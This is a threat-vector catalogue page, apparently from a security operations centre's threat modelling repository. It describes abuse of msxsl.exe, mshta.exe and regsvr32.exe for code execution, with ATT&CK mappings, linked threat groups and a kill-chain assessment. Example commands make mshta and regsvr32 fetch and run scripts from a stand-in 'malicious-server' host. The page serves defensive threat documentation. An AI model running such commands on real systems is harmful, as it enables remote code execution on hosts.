[Catalogue](../README.md) / [Threat vectors](README.md)

# Malicious Code Execution with Windows Utilities

*Threat vector · `threat::1.0` · version 1 · modified 2024-11-04 · TLP:CLEAR*

### 1. Msxsl.exe

**Description**: A command-line XSLT processor that can transform XML data using 
XSL style sheets. Attackers can craft malicious XSL files that execute arbitrary 
code when processed.

Example:

```
msxsl.exe input.xml malicious.xsl
```

### 2. Mshta.exe
**Description**: Executes Microsoft HTML Applications (HTA files). Threat actors use it 
to run malicious scripts hosted locally or remotely.

Example:

```
mshta.exe "http://malicious-server/payload.hta"
```

### 3. Regsvr32.exe
**Description**: Registers and unregisters OLE controls like DLLs and ActiveX controls. 
Threat actors can use it to execute code via scripts.

Example:

```
regsvr32.exe /s /n /u /i:http://malicious-server/script.sct scrobj.dll
```

| Property | Value |
| --- | --- |
| Criticality | Medium |
| Severity | Significant incident |
| Kill chain | Execution |
| Surface | Windows, Active Directory, Azure::Compute::Virtual Machines, Windows::Desktop |
| Actors | [Enterprise] FIN7, FIN7, [Enterprise] Cobalt Group, Cobalt, [Enterprise] APT28, APT28 |
| ATT&CK | [`T1218.005`](https://attack.mitre.org/techniques/T1218/005) System Binary Proxy Execution: Mshta<br>[`T1218.010`](https://attack.mitre.org/techniques/T1218/010) System Binary Proxy Execution: Regsvr32 |
| Detection coverage | None |

> [!WARNING]
> No detection objective addresses this threat vector yet.

**On this page:** [Assessment](#assessment) · [Surface](#surface) · [Actors](#actors) · [ATT&CK techniques](#attck-techniques) · [Chaining](#chaining) · [Metadata](#metadata)

## Assessment

**Criticality: Medium**. A Medium priority incident may affect public health or safety, national security, economic security, foreign relations, civil liberties, or public confidence.

**Terrain:** Threat Actor must have the ability to execute code on a Windows system where the 
specified utilities Msxsl.exe, Mshta.exe, and Regsvr32.exe are present. 
This often requires initial access through phishing, exploitation of vulnerabilities, 
or use of valid credentials.

**Kill chain** (phase 12 of 18, stage Network Propagation): … Discovery → Privilege Escalation → **Execution** → Credential Access → Lateral Movement …

```mermaid
flowchart TB
    accTitle: Kill-chain position
    accDescr: The threat's own phase, and the phases of the threats chained to it.
    subgraph lane1["Initial Foothold"]
        direction LR
        kc1(["Reconnaissance"])
        kc2(["Weaponization"])
        kc3(["Delivery"])
        kc4(["Social Engineering"])
        kc5(["Exploitation"])
        kc6(["Persistence"])
        kc7(["Defense Evasion"])
        kc8(["Command & Control"])
    end
    subgraph lane2["Network Propagation"]
        direction LR
        kc9(["Pivoting"])
        kc10(["Discovery"])
        kc11(["Privilege Escalation"])
        kc12(["Execution<br>this threat"])
        kc13(["Credential Access"])
        kc14(["Lateral Movement"])
    end
    subgraph lane3["Action on Objectives"]
        direction LR
        kc15(["Collection"])
        kc16(["Exfiltration"])
        kc17(["Impact"])
        kc18(["Objectives"])
    end
    kc1 --> kc2
    kc2 --> kc3
    kc3 --> kc4
    kc4 --> kc5
    kc5 --> kc6
    kc6 --> kc7
    kc7 --> kc8
    kc9 --> kc10
    kc10 --> kc11
    kc11 --> kc12
    kc12 --> kc13
    kc13 --> kc14
    kc15 --> kc16
    kc16 --> kc17
    kc17 --> kc18
    lane1 --> lane2 --> lane3
    classDef phase fill:#f9fafb,stroke:#d0d5dd,color:#475467
    classDef focus stroke-width:3px
    class kc1,kc2,kc3,kc4,kc5,kc6,kc7,kc8,kc9,kc10,kc11,kc12,kc13,kc14,kc15,kc16,kc17,kc18 phase
    class kc12 focus
    classDef current fill:#eff8ff,stroke:#1570ef,color:#102a56,stroke-width:3px
    class kc12 current
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane2 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane3 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* stadium = kill-chain phase; bold outline = this page. *Colours:* blue = this threat vector.

| Dimension | Assessment | Description |
| --- | --- | --- |
| Severity | Significant incident | A cyber attack which has a serious impact on a large organisation or on wider / local government, or which poses a considerable risk to central government or (inter)national essential services. |
| Impact | Data Breach<br>Business disruption<br>Reputational Damages<br>Legal and regulatory | Non-public information has been accessed from the outside, and successfully extracted.<br>Business disruption<br>Damages to the organization public view may be achieved by using directly the access gained, or indirectly with data gathered.<br>Legal and regulatory costs |
| Leverage | Elevation of privilege<br>Tampering<br>Spoofing | Capacity to augment leverage over the target system by upgrading the compromised access rights<br>Threat action intending to maliciously change or modify persistent data, such as records in a database, and the alteration of data in transit between two computers over an open network, such as the Internet.<br>Threat action aimed at accessing and use of another user’s credentials, such as username and password. |
| Viability | Likely | Probable (probably) - 55-80% |
| Kill chain | Execution | Techniques that result in execution of attacker-controlled code on a local or remote system. |

## Surface

| Surface | Description |
| --- | --- |
| Windows | Microsoft Windows operating systems (all versions) |
| Active Directory | Microsoft Active Directory on-premises directory services |
| Azure::Compute::Virtual Machines | Azure Virtual Machines |
| Windows::Desktop | Microsoft Windows desktop editions |

## Actors

| Actor | ID | Source | Description |
| --- | --- | --- | --- |
| [[Enterprise] FIN7](https://attack.mitre.org/groups/G0046)<br>*also GOLD NIAGARA, ITG14, Carbon Spider, ELBRUS and 1 more* | `att&ck::G0046` | att&ck | [FIN7](https://attack.mitre.org/groups/G0046) is a financially-motivated threat group that has been active since 2013. |
| FIN7 | `misp::00220228-a5a4-4032-a30d-826bb55aa3fb` | misp | Groups targeting financial organizations or people with significant financial assets. |
| [[Enterprise] Cobalt Group](https://attack.mitre.org/groups/G0080)<br>*also GOLD KINGSWOOD, Cobalt Gang, Cobalt Spider* | `att&ck::G0080` | att&ck | [Cobalt Group](https://attack.mitre.org/groups/G0080) is a financially motivated threat group that has primarily targeted financial institutions since at least 2016. |
| Cobalt | `misp::01967480-c49b-4d4a-a7fa-aef0eaf535fe` | misp | A criminal group dubbed Cobalt is behind synchronized ATM heists that saw machines across Europe, CIS countries (including Russia), and Malaysia being raided simultaneously, in the span of a few hours. |
| [[Enterprise] APT28](https://attack.mitre.org/groups/G0007)<br>*also IRON TWILIGHT, SNAKEMACKEREL, Swallowtail, Group 74 and 11 more* | `att&ck::G0007` | att&ck | [APT28](https://attack.mitre.org/groups/G0007) is a threat group that has been attributed to Russia's General Staff Main Intelligence Directorate (GRU) 85th Main Special Service Center (GTsSS) military unit 26165. |
| APT28 | `misp::5b4ee3ea-eee3-4c8e-8323-85ae32658754` | misp | The Sofacy Group (also known as APT28, Pawn Storm, Fancy Bear and Sednit) is a cyber espionage group believed to have ties to the Russian government. |

## ATT&CK techniques

| Technique | Name | Tactics | Detected by | Summary |
| --- | --- | --- | --- | --- |
| [`T1218.005`](https://attack.mitre.org/techniques/T1218/005) | System Binary Proxy Execution: Mshta | Stealth | *No rule* | Adversaries may abuse mshta.exe to proxy execution of malicious .hta files and Javascript or VBScript through a trusted Windows utility. |
| [`T1218.010`](https://attack.mitre.org/techniques/T1218/010) | System Binary Proxy Execution: Regsvr32 | Stealth | *No rule* | Adversaries may abuse Regsvr32.exe to proxy execution of malicious code. |

## Chaining

```mermaid
flowchart LR
    accTitle: Threat chaining of Malicious Code Execution with Windows Utilities
    accDescr: Threat vectors linked by chaining relations, grouped by kill-chain phase.
    subgraph lane1["Execution"]
        thr1{{"Malicious Code Execution<br>with Windows Utilities"}}
        thr2{{"Abuse of Windows Utilities"}}
    end
    thr2 ==>|"implemented"| thr1
    classDef threat fill:#fdecea,stroke:#b42318,color:#3d0c09
    classDef focus stroke-width:3px
    class thr1,thr2 threat
    class thr1 focus
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* hexagon = threat vector; bold outline = this page. *Lines:* thick line = composition.

### Chaining relations

| Relation | Threat vector | Family | Meaning |
| --- | --- | --- | --- |
| `implements` | [Abuse of Windows Utilities](abuse-of-windows-utilities.md) | atomicity | This TVM is implementing the bigger TVM : Abuse of Windows Utilities |

## Metadata

| Field | Value |
| --- | --- |
| UUID | `d5892ae6-d022-4ac8-858c-c2756067cdac` |
| Schema | `threat::1.0` |
| Version | `1` |
| Created | `2024-11-04` |
| Modified | `2024-11-04` |
| TLP | clear (`TLP:CLEAR`) |
| Organisation | EC DIGIT CSOC (`56b0a0f0-b0bc-47d9-bb46-02f80ae2065a`) |

<!-- Generated by opentide (opentide generate docs). Edit the object's YAML instead: this page is rewritten on every run. -->
